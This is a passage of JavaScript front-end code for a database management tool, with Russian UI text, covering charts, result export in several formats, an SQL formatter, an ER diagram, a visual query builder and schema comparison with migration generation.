    if (numeric) stats.push(['Среднее', avgv != null ? Number(avgv).toFixed(3) : '—']);
    const grid = el('div', 'db-prof-stats');
    for (const [k, v] of stats) {
      const cell = el('div', 'db-prof-stat');
      const valEl = el('span', 'db-prof-v', v == null ? 'NULL' : String(v)); valEl.dataset.noI18n = '';
      cell.append(el('span', 'db-prof-k', k), valEl);
      grid.appendChild(cell);
    }
    host.appendChild(grid);
    host.appendChild(el('h4', 'db-struct-h', 'Топ значений'));
    const topHost = el('div', 'db-prof-top'); topHost.innerHTML = '<div class="git-loading">…</div>'; host.appendChild(topHost);
    const top = await lite.db.queryRo(connId, `SELECT ${c} AS v, COUNT(*) AS n FROM ${tbl}${wh} GROUP BY ${c} ORDER BY n DESC LIMIT 10`, roOpts);
    topHost.innerHTML = '';
    if (top.error) { topHost.appendChild(el('div', 'docker-err', top.error)); return; }
    const maxN = Math.max(1, ...top.rows.map((r) => Number(r[1]) || 0));
    for (const [v, n] of top.rows) {
      const row = el('div', 'db-prof-bar-row');
      const lblEl = el('span', 'db-prof-bar-label', v == null ? 'NULL' : String(v)); lblEl.dataset.noI18n = '';
      row.append(lblEl);
      const track = el('div', 'db-prof-bar-track'); const fill = el('div', 'db-prof-bar-fill'); fill.style.width = (Number(n) / maxN * 100) + '%'; track.appendChild(fill);
      row.append(track, el('span', 'db-prof-bar-n', String(n)));
      topHost.appendChild(row);
    }
  }
  // ── графики (Chart.js, статический импорт): несколько типов + выгрузка PNG ──
  const CHART_TYPES = [
    { id: 'bar', label: 'Столбцы' }, { id: 'line', label: 'Линия' }, { id: 'area', label: 'Область' },
    { id: 'horizontalBar', label: 'Гориз. столбцы' }, { id: 'pie', label: 'Круговая' }, { id: 'doughnut', label: 'Кольцо' },
    { id: 'radar', label: 'Радар' }, { id: 'scatter', label: 'Точечная' },
  ];
  const CHART_ALIAS = { column: 'bar', columns: 'bar', donut: 'doughnut', hbar: 'horizontalBar', horizontal: 'horizontalBar', 'horizontal-bar': 'horizontalBar', point: 'scatter', dot: 'scatter' };
  function normChartType(t) { t = String(t || 'bar').toLowerCase(); if (CHART_ALIAS[t]) t = CHART_ALIAS[t]; return CHART_TYPES.some((x) => x.id === t) ? t : 'bar'; }
  const CHART_PALETTE = ['#6cb6ff', '#7ee787', '#f0883e', '#b794f6', '#ff7b72', '#39c5cf', '#e3b341', '#db61a2', '#a5d6ff', '#56d364'];
  function cssVar(name, fb) { try { const v = getComputedStyle(document.documentElement).getPropertyValue(name).trim(); return v || fb; } catch (_) { return fb; } }
  function buildChartConfig(type, columns, rows, spec) {
    type = normChartType(type);
    const xi = columns.indexOf(spec.x);
    const ys = (spec.y || []).map((c) => ({ name: c, i: columns.indexOf(c) })).filter((o) => o.i >= 0);
    const data = rows.slice(0, 100);
    const text = cssVar('--text', '#e6edf3'), grid = cssVar('--border', '#30363d');
    const num = (v) => { const n = Number(v); return Number.isNaN(n) ? null : n; };
    const labels = data.map((r) => r[xi] == null ? '∅' : String(r[xi]));
    const common = { responsive: true, maintainAspectRatio: false, plugins: { legend: { labels: { color: text } }, title: spec.title ? { display: true, text: spec.title, color: text } : { display: false } } };
    if (type === 'pie' || type === 'doughnut') { const yi = ys.length ? ys[0].i : -1; return { type, data: { labels, datasets: [{ data: data.map((r) => num(r[yi])), backgroundColor: labels.map((_, k) => CHART_PALETTE[k % CHART_PALETTE.length]) }] }, options: common }; }
    if (type === 'radar') { const datasets = ys.map((o, k) => ({ label: o.name, data: data.map((r) => num(r[o.i])), borderColor: CHART_PALETTE[k % CHART_PALETTE.length], backgroundColor: CHART_PALETTE[k % CHART_PALETTE.length] + '55' })); return { type: 'radar', data: { labels, datasets }, options: { ...common, scales: { r: { angleLines: { color: grid }, grid: { color: grid }, pointLabels: { color: text }, ticks: { color: text, backdropColor: 'transparent' } } } } }; }
    if (type === 'scatter') { const yi = ys.length ? ys[0].i : -1; return { type: 'scatter', data: { datasets: [{ label: (ys[0] && ys[0].name) || 'y', data: data.map((r) => ({ x: num(r[xi]), y: num(r[yi]) })).filter((p) => p.x != null && p.y != null), backgroundColor: CHART_PALETTE[0] }] }, options: { ...common, scales: { x: { ticks: { color: text }, grid: { color: grid } }, y: { ticks: { color: text }, grid: { color: grid } } } } }; }
    const cfgType = type === 'area' ? 'line' : (type === 'horizontalBar' ? 'bar' : type);
    const fill = type === 'area'; const indexAxis = type === 'horizontalBar' ? 'y' : 'x';
    const datasets = ys.map((o, k) => ({ label: o.name, data: data.map((r) => num(r[o.i])), borderColor: CHART_PALETTE[k % CHART_PALETTE.length], backgroundColor: cfgType === 'line' ? CHART_PALETTE[k % CHART_PALETTE.length] + '33' : CHART_PALETTE[k % CHART_PALETTE.length], fill, tension: 0.25, pointRadius: 2, borderWidth: 2 }));
    return { type: cfgType, data: { labels, datasets }, options: { ...common, indexAxis, scales: { x: { ticks: { color: text, maxRotation: 55, autoSkip: true }, grid: { color: grid } }, y: { ticks: { color: text }, grid: { color: grid } } } } };
  }
  async function renderChartCanvas(container, type, columns, rows, spec, opts = {}) {
    container.innerHTML = '';
    const wrap = el('div', 'db-chart-canvaswrap'); const canvas = document.createElement('canvas'); wrap.appendChild(canvas); container.appendChild(wrap);
    let instance;
    try { instance = new Chart(canvas, buildChartConfig(type, columns, rows, spec)); }
    catch (e) { container.innerHTML = ''; container.appendChild(el('div', 'docker-err', 'Не построить график: ' + (e.message || e))); return null; }
    if (opts.download) { const dl = iconBtn('db-chart-dl', 'download', 'Скачать PNG', 14); dl.onclick = () => downloadCanvas(canvas, (spec.title || 'chart')); wrap.appendChild(dl); }
    if (rows.length > 100) container.appendChild(el('div', 'db-er-note', `показаны первые 100 из ${rows.length} строк`));
    return { instance, canvas };
  }
  function downloadCanvas(canvas, name) { try { const a = document.createElement('a'); a.href = canvas.toDataURL('image/png'); a.download = (name || 'chart').replace(/[^\w.-]+/g, '_') + '.png'; a.click(); } catch (_) { toast('Не удалось сохранить картинку', { kind: 'err' }); } }
  // destroy Chart.js instances under a root before it's torn down (avoids leaking instances)
  function destroyChartsIn(root) { if (!root) return; root.querySelectorAll('canvas').forEach((cv) => { const c = Chart.getChart(cv); if (c) { try { c.destroy(); } catch (_) {} } }); }
  function openChart(columns, colTypes, rows) {
    if (!rows || !rows.length) { toast('Нет данных для графика'); return; }
    const { m } = makeModal('<h2>График</h2>', () => { if (cur && cur.instance) { try { cur.instance.destroy(); } catch (_) {} } }); m.classList.add('db-modal', 'db-chart-modal');
    const ctrls = el('div', 'db-chart-ctrls'); m.appendChild(ctrls);
    const area = el('div', 'db-chart-area'); m.appendChild(area);
    const lab = (t, node) => { const w = el('div', 'db-field'); w.append(el('label', null, t), node); return w; };
    const tSel = el('select'); CHART_TYPES.forEach((t) => tSel.appendChild(new Option(t.label, t.id)));
    const xSel = el('select'); columns.forEach((c) => xSel.appendChild(new Option(c, c)));
    const ySel = el('select'); columns.forEach((c, i) => { if (!colTypes || colTypes[i] === 'number') ySel.appendChild(new Option(c, c)); }); if (!ySel.options.length) columns.forEach((c) => ySel.appendChild(new Option(c, c)));
    const dl = el('button', 'btn', 'Скачать PNG');
    ctrls.append(lab('Тип', tSel), lab('Ось X', xSel), lab('Ось Y', ySel), dl);
    let cur = null;
    const draw = async () => { if (cur && cur.instance) { try { cur.instance.destroy(); } catch (_) {} } cur = await renderChartCanvas(area, tSel.value, columns, rows, { x: xSel.value, y: [ySel.value], title: '' }); };
    [tSel, xSel, ySel].forEach((s) => s.onchange = draw);
    dl.onclick = () => { if (cur && cur.canvas) downloadCanvas(cur.canvas, 'chart'); };
    draw();
  }
  function copyInList(colName, ci, rows) {
    const vals = [...new Set(rows.map((r) => r[ci]).filter((v) => v != null))];
    lite.copyText(`${qIdent(colName)} IN (${vals.map(lit).join(', ')})`); toast(`Скопировано значений: ${vals.length}`);
  }
  function copyResultAs(fmt, columns, rows, name) {
    let text;
    const cell = (v) => (v == null ? '' : fmtVal(v));   // двоичные — hex, JSON — текстом
    if (fmt === 'markdown') { text = '| ' + columns.join(' | ') + ' |\n| ' + columns.map(() => '---').join(' | ') + ' |\n' + rows.map((r) => '| ' + r.map((v) => cell(v).replace(/\|/g, '\\|').replace(/\n/g, ' ')).join(' | ') + ' |').join('\n'); }
    else if (fmt === 'csv') { const esc = (v) => { const c = cell(v); return /[",\n]/.test(c) ? '"' + c.replace(/"/g, '""') + '"' : c; }; text = [columns.join(','), ...rows.map((r) => r.map(esc).join(','))].join('\n'); }
    else if (fmt === 'json') { text = JSON.stringify(rows.map((r) => Object.fromEntries(columns.map((c, i) => [c, isBinary(r[i]) ? fmtVal(r[i]) : r[i]]))), null, 2); }
    else { text = rows.map((r) => `INSERT INTO ${qIdent(name || 'tbl')} (${columns.map(qIdent).join(', ')}) VALUES (${r.map(lit).join(', ')});`).join('\n'); }
    lite.copyText(text); toast(`Скопировано строк: ${rows.length}`);
  }
  // reverse-FK: tables whose foreign key points at t.table.colName → open filtered by the value
  async function showUsages(t, colName, val) {
    const rels = await getRelations();
    const refs = rels.filter((r) => r.toTable === t.table && (r.toSchema || t.schema) === t.schema && r.toColumn === colName);
    if (!refs.length) { toast('Нет таблиц, ссылающихся на ' + t.table + '.' + colName); return; }
    if (refs.length === 1) { const r = refs[0]; openTableFiltered(r.fromSchema || t.schema, r.fromTable, `${qIdent(r.fromColumn)} = ${lit(val)}`); return; }
    const items = refs.map((r) => ({ label: `${r.fromTable}.${r.fromColumn}`, action: () => openTableFiltered(r.fromSchema || t.schema, r.fromTable, `${qIdent(r.fromColumn)} = ${lit(val)}`) }));
    const x = (innerWidth / 2) | 0, y = 120; showMenu(x, y, items);
  }
  function autorun(sqlText) { openSqlTab(sqlText); const t = tabs[tabs.length - 1]; setTimeout(() => runSql(t), 60); }
  async function insertTemplate(schema, table) {
    const meta = await getMeta(schema, table); if (meta.error) { toast(meta.error, { kind: 'err' }); return; }
    const cols = meta.columns.filter((c) => !c.autoinc);
    const sqlText = `INSERT INTO ${qual(schema, table)} (${cols.map((c) => qIdent(c.name)).join(', ')})\nVALUES (${cols.map((c) => c.nullable ? 'NULL' : `''`).join(', ')});`;
    openSqlTab(sqlText);
  }

  // ============================================================ export (full table / current result)
  // DataGrip-style: many formats, custom dropdown, remembered destination dir, copy-to-clipboard.
  const EXPORT_FORMATS = [
    { id: 'csv', ext: 'csv', label: 'CSV', desc: 'значения через запятую' },
    { id: 'tsv', ext: 'tsv', label: 'TSV', desc: 'значения через табуляцию' },
    { id: 'json', ext: 'json', label: 'JSON', desc: 'массив объектов' },
    { id: 'jsonl', ext: 'jsonl', label: 'JSON Lines', desc: 'по объекту на строку (NDJSON)' },
    { id: 'sql', ext: 'sql', label: 'SQL INSERT', desc: 'операторы INSERT' },
    { id: 'markdown', ext: 'md', label: 'Markdown', desc: 'таблица Markdown' },
    { id: 'html', ext: 'html', label: 'HTML', desc: '<table> для вставки' },
    { id: 'xml', ext: 'xml', label: 'XML', desc: '<rows><row>…' },
  ];
  const xmlEsc = (s) => String(s).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
  function formatResult(fmt, columns, rows, name) {
    const sqlV = lit;   // строки — в кавычках, числа — как есть, двоичные — X'…'
    const cell = (v) => (v == null ? '' : fmtVal(v));
    if (fmt === 'csv') { const esc = (v) => v == null ? '' : /[",\n]/.test(cell(v)) ? '"' + cell(v).replace(/"/g, '""') + '"' : cell(v); return [columns.join(','), ...rows.map((r) => r.map(esc).join(','))].join('\n'); }
    if (fmt === 'tsv') { const esc = (v) => cell(v).replace(/[\t\n\r]/g, ' '); return [columns.join('\t'), ...rows.map((r) => r.map(esc).join('\t'))].join('\n'); }
    const jv = (v) => (isBinary(v) ? fmtVal(v) : v);   // двоичные — hex-строкой, а не объектом {"0":137,…}
    if (fmt === 'json') return JSON.stringify(rows.map((r) => Object.fromEntries(columns.map((c, i) => [c, jv(r[i])]))), null, 2);
    if (fmt === 'jsonl') return rows.map((r) => JSON.stringify(Object.fromEntries(columns.map((c, i) => [c, jv(r[i])])))).join('\n');
    if (fmt === 'sql') return rows.map((r) => `INSERT INTO ${qIdent(name || 'tbl')} (${columns.map(qIdent).join(', ')}) VALUES (${r.map(sqlV).join(', ')});`).join('\n');
    if (fmt === 'markdown') return '| ' + columns.join(' | ') + ' |\n| ' + columns.map(() => '---').join(' | ') + ' |\n' + rows.map((r) => '| ' + r.map((v) => cell(v).replace(/\|/g, '\\|').replace(/\n/g, ' ')).join(' | ') + ' |').join('\n');
    if (fmt === 'html') return `<table>\n  <thead><tr>${columns.map((c) => `<th>${xmlEsc(c)}</th>`).join('')}</tr></thead>\n  <tbody>\n${rows.map((r) => '    <tr>' + r.map((v) => `<td>${xmlEsc(cell(v))}</td>`).join('') + '</tr>').join('\n')}\n  </tbody>\n</table>`;
    // имя колонки не обязано быть допустимым XML-тегом («order id», «2023», «сумма, ₽») — чистим
    const tag = (c) => { const t0 = String(c).replace(/[^\p{L}\p{N}_.-]/gu, '_'); return /^[\p{L}_]/u.test(t0) ? t0 : '_' + t0; };
    if (fmt === 'xml') return `<rows>\n${rows.map((r) => '  <row>' + columns.map((c, i) => `<${tag(c)}>${xmlEsc(cell(r[i]))}</${tag(c)}>`).join('') + '</row>').join('\n')}\n</rows>`;
    return '';
  }
  // lightweight custom dropdown (styled) — value/label/desc; calls onChange(id)
  function customSelect(options, value, onChange) {
    const wrap = el('div', 'db-csel'); let cur = value;
    const btn = el('button', 'db-csel-btn');
    const lab = el('span', 'db-csel-lab'); const car = icon('chevron-down', 13); car.classList.add('db-csel-car');
    btn.append(lab, car);
    const menu = el('div', 'db-csel-menu hidden');
    const paint = () => { const o = options.find((x) => x.id === cur) || options[0]; lab.textContent = o.label; };
    const closeMenu = () => { menu.classList.add('hidden'); document.removeEventListener('mousedown', onDoc); };
    const onDoc = (e) => { if (!wrap.contains(e.target)) closeMenu(); };
    btn.onclick = (e) => { e.preventDefault(); e.stopPropagation(); const hid = menu.classList.contains('hidden'); if (hid) { menu.classList.remove('hidden'); document.addEventListener('mousedown', onDoc); } else closeMenu(); };
    for (const o of options) {
      const it = el('div', 'db-csel-item' + (o.id === cur ? ' on' : ''));
      it.append(el('span', 'db-csel-item-lab', o.label)); if (o.desc) it.append(el('span', 'db-csel-item-desc', o.desc));
      it.onclick = () => { cur = o.id; paint(); menu.querySelectorAll('.db-csel-item.on').forEach((x) => x.classList.remove('on')); it.classList.add('on'); closeMenu(); onChange && onChange(o.id); };
      menu.appendChild(it);
    }
    paint(); wrap.append(btn, menu);
    return { element: wrap, get: () => cur };
  }
  async function exportTable(t) {
    toast('Выгрузка всей таблицы…');
    const r = await lite.db.fetchAll(dbActiveId, t.schema, t.table, { where: t.where, orderBy: t.orderBy, orderDir: t.orderDir });
    if (r.error) { toast(r.error, { kind: 'err' }); return; }
    if (r.total != null && r.total > r.rows.length) toast(`Выгружены первые ${r.rows.length} строк из ${r.total} — для полной выгрузки сузьте фильтр или выгрузите частями через SQL`, { kind: 'warn', ttl: 9000 });
    openExportModal(r, t.table);
  }
  function openExportModal(result, name) {
    if (!result || !result.columns || !result.columns.length) { toast('Нет данных для экспорта'); return; }
    const { columns, rows } = result;
    const { m, close } = makeModal('<h2>Экспорт данных</h2>'); m.classList.add('db-modal', 'db-export-modal');
    m.appendChild(el('div', 'db-exp-sub', `${name || 'результат'} · строк: ${rows.length} · колонок: ${columns.length}`));
    let fmtId = dbUi.exportFmt && EXPORT_FORMATS.some((f) => f.id === dbUi.exportFmt) ? dbUi.exportFmt : 'csv';
    const fRow = el('div', 'db-exp-field'); fRow.append(el('label', null, 'Формат'));
    const sel = customSelect(EXPORT_FORMATS, fmtId, (id) => { fmtId = id; dbUi.exportFmt = id; saveDbUi(); refreshPreview(); });
    fRow.appendChild(sel.element); m.appendChild(fRow);
    const pRow = el('div', 'db-exp-field'); pRow.append(el('label', null, 'Папка сохранения'));
    const pathIn = el('input', 'db-exp-path'); pathIn.placeholder = 'по умолчанию — последняя'; pathIn.value = dbUi.exportDir || '';
    const browse = iconBtn('drow-act', 'folder', 'Выбрать папку', 14); browse.onclick = async () => { const d = await lite.db.chooseDir(); if (d && d.ok) { pathIn.value = d.path; dbUi.exportDir = d.path; saveDbUi(); } };
    const pWrap = el('div', 'db-exp-pathwrap'); pWrap.append(pathIn, browse); pRow.appendChild(pWrap); m.appendChild(pRow);
    const prev = el('pre', 'db-exp-preview'); prev.dataset.noI18n = '';
    const refreshPreview = () => { const txt = formatResult(fmtId, columns, rows.slice(0, 30), name); prev.textContent = txt.length > 4000 ? txt.slice(0, 4000) + '\n…' : txt; };
    refreshPreview();
    m.appendChild(el('div', 'db-exp-prevhint', 'Предпросмотр (первые 30 строк)')); m.appendChild(prev);
    const acts = el('div', 'gm-actions'); acts.style.marginTop = '12px';
    const copy = el('button', 'btn', 'Копировать в буфер'); copy.onclick = () => { const text = formatResult(fmtId, columns, rows, name); lite.copyText(text); toast(`Скопировано строк: ${rows.length}`); };
    const saveBtn = el('button', 'btn primary', 'Сохранить в файл…'); saveBtn.onclick = async () => {
      const fmt = EXPORT_FORMATS.find((f) => f.id === fmtId); const text = formatResult(fmtId, columns, rows, name);
      const dir = (pathIn.value || dbUi.exportDir || '').trim();
      const fname = `${name || 'export'}.${fmt.ext}`;
      const defPath = dir ? dir.replace(/[/\\]+$/, '') + '/' + fname : fname;
      const r = await lite.db.saveText(defPath, text);
      if (r && r.ok) { toast('Сохранено: ' + r.path, { ttl: 7000 }); const d = r.path.replace(/[/\\][^/\\]*$/, ''); if (d) { dbUi.exportDir = d; saveDbUi(); } close(); }
      else if (r && r.error) toast(r.error, { kind: 'err' });
    };
    const toViewer = el('button', 'btn', 'В вивер'); toViewer.title = 'Открыть результат файлом в окне «Проект» (вивер кода)';
    toViewer.onclick = async () => {
      const fmt = EXPORT_FORMATS.find((f) => f.id === fmtId); const text = formatResult(fmtId, columns, rows, name);
      const r = await lite.editorBus.openTextInViewer(`${name || 'export'}.${fmt.ext}`, text);
      if (r && r.ok) { toast('Открываю в вивере…', { ttl: 3000 }); close(); }
      else toast((r && r.error) || 'Не удалось открыть в вивере', { kind: 'err' });
    };
    const cancel = el('button', 'btn', 'Отмена'); cancel.onclick = close;
    acts.append(copy, toViewer, saveBtn, cancel); m.appendChild(acts);
  }

  // ============================================================ SQL formatter (lightweight, no deps)
  function formatSql(s) {
    // Трогаем только код. Раньше форматирование шло по всему тексту: в строке 'paid  from  shop'
    // схлопывались пробелы и перед from вставлялся перенос (другое значение литерала), "Order From"
    // превращался в другой идентификатор, а конец строчного комментария съедался, и следующий код
    // («, b») уходил в комментарий. Строки, идентификаторы в кавычках и комментарии прячем за метки.
    const src = String(s), keep = [];
    let out = sqlSegments(src).map((seg) => {
      const part = src.slice(seg.from, seg.to);
      if (seg.code) return part;
      keep.push(part.startsWith('--') ? part + '\n' : part);   // строчный комментарий кончается переводом строки
      return '\u0000' + (keep.length - 1) + '\u0000';
    }).join('');
    out = out.replace(/\s+/g, ' ').trim();
    const breakBefore = ['from', 'where', 'order by', 'group by', 'having', 'limit', 'offset', 'left join', 'right join', 'inner join', 'join', 'union all', 'union', 'set', 'values'];
    for (const k of breakBefore) out = out.replace(new RegExp('\\s+' + k.replace(/ /g, '\\s+') + '\\b', 'gi'), '\n' + k.toUpperCase());
    out = out.replace(/\s+(and|or)\b/gi, '\n  $1');
    out = out.replace(/\bselect\b/gi, 'SELECT');
    return out.replace(/\u0000(\d+)\u0000/g, (_m, i) => keep[+i]).replace(/\s+$/, '');
  }

  // ============================================================ ER diagram (SVG, draggable)
  async function renderErTab(body, _t) {
    const host2 = el('div', 'db-er'); body.appendChild(host2); host2.innerHTML = '<div class="git-loading">Чтение связей…</div>';
    const rel = await lite.db.relations(dbActiveId);
    host2.innerHTML = '';
    if (rel.error) { host2.appendChild(el('div', 'docker-err', rel.error)); return; }
    const relations = rel.relations || [];
    // collect tables (from schema) and their columns from cache
    // SQLite: схема в дереве — «main», а связи приходят без схемы; без нормализации каждая таблица
    // рисовалась дважды (блок из дерева без линий + блок из связей)
    const sqlite = dbActiveConn && dbActiveConn.type === 'sqlite';
    const fullKey = (sc, tb) => (sqlite || !sc ? tb : sc + '.' + tb);
    const tableSet = new Set();
    for (const sch of (dbSchema?.schemas || [])) for (const tb of sch.tables) if (!tb.view) tableSet.add(fullKey(sch.name, tb.name));
    for (const r of relations) { tableSet.add(fullKey(r.fromSchema, r.fromTable)); tableSet.add(fullKey(r.toSchema, r.toTable)); }
    const names = [...tableSet];
    if (!names.length) { host2.appendChild(el('div', 'docker-empty', 'Нет таблиц для диаграммы.')); return; }
    // grid layout
    const cols = Math.ceil(Math.sqrt(names.length)); const BW = 150, BH = 26, GX = 210, GY = 120;
    const pos = new Map();
    names.forEach((n, i) => pos.set(n, { x: 30 + (i % cols) * GX, y: 30 + Math.floor(i / cols) * GY }));
    const W = 60 + cols * GX, H = 80 + Math.ceil(names.length / cols) * GY;
    const svgNS = 'http://www.w3.org/2000/svg';
    const svg = document.createElementNS(svgNS, 'svg'); svg.setAttribute('class', 'db-er-svg'); svg.setAttribute('width', W); svg.setAttribute('height', H);
    const linesG = document.createElementNS(svgNS, 'g'); svg.appendChild(linesG);
    const boxesG = document.createElementNS(svgNS, 'g'); svg.appendChild(boxesG);
    function drawLines() {
      linesG.innerHTML = '';
      for (const r of relations) {
        const a = pos.get(fullKey(r.fromSchema, r.fromTable)), b = pos.get(fullKey(r.toSchema, r.toTable)); if (!a || !b) continue;
        const x1 = a.x + BW / 2, y1 = a.y + BH / 2, x2 = b.x + BW / 2, y2 = b.y + BH / 2;
        const path = document.createElementNS(svgNS, 'path');
        const mx = (x1 + x2) / 2;
        path.setAttribute('d', `M ${x1} ${y1} C ${mx} ${y1}, ${mx} ${y2}, ${x2} ${y2}`);
        path.setAttribute('class', 'db-er-line'); linesG.appendChild(path);
      }
    }
    function drawBoxes() {
      boxesG.innerHTML = '';
      for (const n of names) {
        const p = pos.get(n);
        const g = document.createElementNS(svgNS, 'g'); g.setAttribute('transform', `translate(${p.x},${p.y})`); g.setAttribute('class', 'db-er-box');
        const rect = document.createElementNS(svgNS, 'rect'); rect.setAttribute('width', BW); rect.setAttribute('height', BH); rect.setAttribute('rx', 6); g.appendChild(rect);
        const txt = document.createElementNS(svgNS, 'text'); txt.setAttribute('x', 8); txt.setAttribute('y', 17); txt.textContent = n.includes('.') ? n.split('.').slice(-1)[0] : n; g.appendChild(txt);
        g.onmousedown = (e) => {
          e.preventDefault(); const sx = e.clientX, sy = e.clientY, ox = p.x, oy = p.y;
          const mv = (ev) => { p.x = ox + (ev.clientX - sx); p.y = oy + (ev.clientY - sy); g.setAttribute('transform', `translate(${p.x},${p.y})`); drawLines(); };
          const up = () => { document.removeEventListener('mousemove', mv); document.removeEventListener('mouseup', up); };
          document.addEventListener('mousemove', mv); document.addEventListener('mouseup', up);
        };
        g.ondblclick = () => { const nm = n.includes('.') ? n.split('.').slice(-1)[0] : n; const sc = n.includes('.') ? n.split('.')[0] : null; openTableTab(sc, nm, false); };
        boxesG.appendChild(g);
      }
    }
    drawLines(); drawBoxes();
    const note = el('div', 'db-er-note', `${names.length} таблиц · ${relations.length} связей · тяните блоки, двойной клик — открыть`);
    host2.append(note, svg);
  }

  // ============================================================ query builder (visual)
  async function renderBuilderTab(body, _t) {
    const host2 = el('div', 'db-qb'); body.appendChild(host2);
    host2.appendChild(el('div', 'db-qb-title', 'Конструктор запроса'));
    const tableSel = el('select', 'db-qb-sel');
    const all = [];
    for (const sch of (dbSchema?.schemas || [])) for (const tb of sch.tables) all.push({ schema: sch.name, table: tb.name });
    tableSel.appendChild(new Option('— выберите таблицу —', ''));
    for (const a of all) { const o = new Option((a.schema ? a.schema + '.' : '') + a.table, JSON.stringify(a)); tableSel.appendChild(o); }
    host2.append(labelWrap('Таблица', tableSel));
    const colsBox = el('div', 'db-qb-cols');
    const whereIn = el('input', 'db-qb-where'); whereIn.placeholder = 'условие WHERE (опц.)';
    const orderIn = el('input', 'db-qb-order'); orderIn.placeholder = 'ORDER BY (опц.)';
    const limitIn = el('input', 'db-qb-limit'); limitIn.type = 'number'; limitIn.value = '100'; limitIn.placeholder = 'LIMIT';
    const out = el('pre', 'db-qb-out'); out.dataset.noI18n = '';
    const build = () => {
      const sel = tableSel.value ? JSON.parse(tableSel.value) : null; if (!sel) { out.textContent = ''; return; }
      const checked = [...colsBox.querySelectorAll('input:checked')].map((x) => qIdent(x.value));
      const colList = checked.length ? checked.join(', ') : '*';
      let s = `SELECT ${colList}\nFROM ${qual(sel.schema, sel.table)}`;
      if (whereIn.value.trim()) s += `\nWHERE ${whereIn.value.trim()}`;
      if (orderIn.value.trim()) s += `\nORDER BY ${orderIn.value.trim()}`;
      if (limitIn.value.trim()) s += `\nLIMIT ${+limitIn.value || 100}`;
      out.textContent = s + ';';
    };
    tableSel.onchange = async () => {
      colsBox.innerHTML = ''; const sel = tableSel.value ? JSON.parse(tableSel.value) : null; if (!sel) { build(); return; }
      const meta = await getMeta(sel.schema, sel.table); if (meta.error) { build(); return; }
      for (const c of meta.columns) { const lab = el('label', 'db-qb-collabel'); const cb = el('input'); cb.type = 'checkbox'; cb.value = c.name; cb.onchange = build; lab.append(cb, document.createTextNode(' ' + c.name)); colsBox.appendChild(lab); }
      build();
    };
    [whereIn, orderIn, limitIn].forEach((x) => x.oninput = build);
    host2.append(el('div', 'db-qb-collabel-h', 'Колонки'), colsBox, labelWrap('WHERE', whereIn), labelWrap('ORDER BY', orderIn), labelWrap('LIMIT', limitIn));
    const actions = el('div', 'gm-actions');
    const openBtn = el('button', 'btn primary', 'Открыть в SQL-консоли'); openBtn.onclick = () => { if (out.textContent) openSqlTab(out.textContent); };
    const runBtn = el('button', 'btn', 'Выполнить'); runBtn.onclick = () => { if (out.textContent) autorun(out.textContent); };
    actions.append(openBtn, runBtn); host2.append(el('div', 'db-qb-out-h', 'SQL'), out, actions);
  }
  function labelWrap(label, node) { const w = el('div', 'db-field'); w.appendChild(el('label', null, label)); w.appendChild(node); return w; }

  // ============================================================ schema diff (two connections)
  async function renderDiffTab(body, _t) {
    const host2 = el('div', 'db-diff'); body.appendChild(host2);
    host2.appendChild(el('div', 'db-qb-title', 'Сравнение схем'));
    const sel = el('select', 'db-qb-sel'); sel.appendChild(new Option('— другое подключение —', ''));
    try { const list = (await lite.db.list()).connections || []; for (const c of list) if (c.id !== dbActiveId) sel.appendChild(new Option(c.name, c.id)); } catch (_) {}
    host2.append(labelWrap('Сравнить с', sel));
    const go = el('button', 'btn primary', 'Сравнить'); host2.appendChild(go);
    const result = el('div', 'db-diff-result'); host2.appendChild(result);
    go.onclick = async () => {
      if (!sel.value) { toast('Выберите подключение'); return; }
      result.innerHTML = '<div class="git-loading">Сравниваю схемы…</div>';
      const [a, b] = await Promise.all([lite.db.columns(dbActiveId), lite.db.columns(sel.value)]);
      if (a.error || b.error) { result.innerHTML = ''; result.appendChild(el('div', 'docker-err', a.error || b.error)); return; }
      result.innerHTML = '';
      const A = a.columns || {}, B = b.columns || {};
      const allTables = [...new Set([...Object.keys(A), ...Object.keys(B)])].sort();
      const diffList = [];
      for (const name of allTables) {
        const ca = A[name], cb = B[name];
        if (!cb) diffList.push({ name, status: 'только здесь' });
        else if (!ca) diffList.push({ name, status: 'только там' });
        else { const sa = new Set(ca), sb = new Set(cb); const onlyA = ca.filter((x) => !sb.has(x)), onlyB = cb.filter((x) => !sa.has(x)); if (onlyA.length || onlyB.length) diffList.push({ name, status: 'различаются', onlyA, onlyB }); }
      }
      if (!diffList.length) { result.appendChild(el('div', 'docker-empty', 'Схемы идентичны по таблицам и колонкам.')); return; }
      const tbl = document.createElement('table'); tbl.className = 'db-struct-table';
      tbl.innerHTML = '<thead><tr><th>Таблица</th><th>Статус</th><th>Различия колонок</th></tr></thead>';
      const tb = document.createElement('tbody');
      for (const d of diffList) { const detail = d.status === 'различаются' ? [d.onlyA.length ? '−тут: ' + d.onlyA.join(', ') : '', d.onlyB.length ? '+там: ' + d.onlyB.join(', ') : ''].filter(Boolean).join('; ') : ''; const tr = document.createElement('tr'); for (const v of [d.name, d.status, detail]) { const td = document.createElement('td'); td.textContent = v; tr.appendChild(td); } tb.appendChild(tr); }
      tbl.appendChild(tb);
      const info = el('div', 'db-result-info'); info.append(el('span', null, `Расхождений: ${diffList.length}`));
      const migBtn = el('button', 'db-exp-btn', 'Сгенерировать миграцию →'); migBtn.title = 'ALTER/CREATE, приводящие текущую БД к выбранной'; migBtn.onclick = async () => { migBtn.textContent = 'Генерирую…'; const sqlText = await genMigration(diffList, sel.value); migBtn.textContent = 'Сгенерировать миграцию →'; openSqlTab('-- Миграция: текущая → ' + (sel.options[sel.selectedIndex].text) + '\n-- Просмотрите перед выполнением (DROP закомментированы)\n\n' + sqlText); };
      info.appendChild(migBtn);
      result.appendChild(info); result.appendChild(tbl);
    };
  }
  async function genMigration(diffs, targetId) {
    const out = [];
    for (const d of diffs) {
      const dot = d.name.indexOf('.'); const schema = dot >= 0 ? d.name.slice(0, dot) : null; const table = dot >= 0 ? d.name.slice(dot + 1) : d.name;
      if (d.status === 'только там') { const m = await lite.db.tableMeta(targetId, schema, table); out.push(m.error ? `-- не удалось получить DDL для ${d.name}: ${m.error}` : m.ddl); }
      else if (d.status === 'только здесь') { out.push(`-- DROP TABLE ${qual(schema, table)};  -- есть только в текущей БД`); }
      else {
